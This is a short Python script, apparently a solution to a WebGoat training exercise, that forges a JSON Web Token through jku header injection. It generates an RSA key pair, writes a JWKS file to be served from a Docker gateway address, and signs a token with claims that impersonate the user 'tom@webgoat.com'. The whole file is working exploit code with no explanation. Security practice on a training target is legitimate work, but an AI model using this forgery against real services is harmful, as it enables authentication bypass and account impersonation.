#!/usr/bin/env python3
from jwcrypto import jwk, jwt
import json

JKU = "http://172.17.0.1:9000/jwks.json"   # шлюз Docker
KID = "my-key"

key = jwk.JWK.generate(kty='RSA', size=2048, kid=KID, alg='RS256', use='sig')
pub = json.loads(key.export_public()); pub['alg']='RS256'; pub['use']='sig'
json.dump({"keys":[pub]}, open('jwks.json','w'), indent=2)

header = {"alg":"RS256","typ":"JWT","kid":KID,"jku":JKU}
payload = {"Email":"tom@webgoat.com","Role":["Cat"],"aud":"webgoat.org",
           "exp":1818905304,"iat":1524210904,"iss":"WebGoat Token Builder",
           "sub":"tom@webgoat.com","username":"Tom"}
t = jwt.JWT(header=header, claims=payload); t.make_signed_token(key)
print(t.serialize())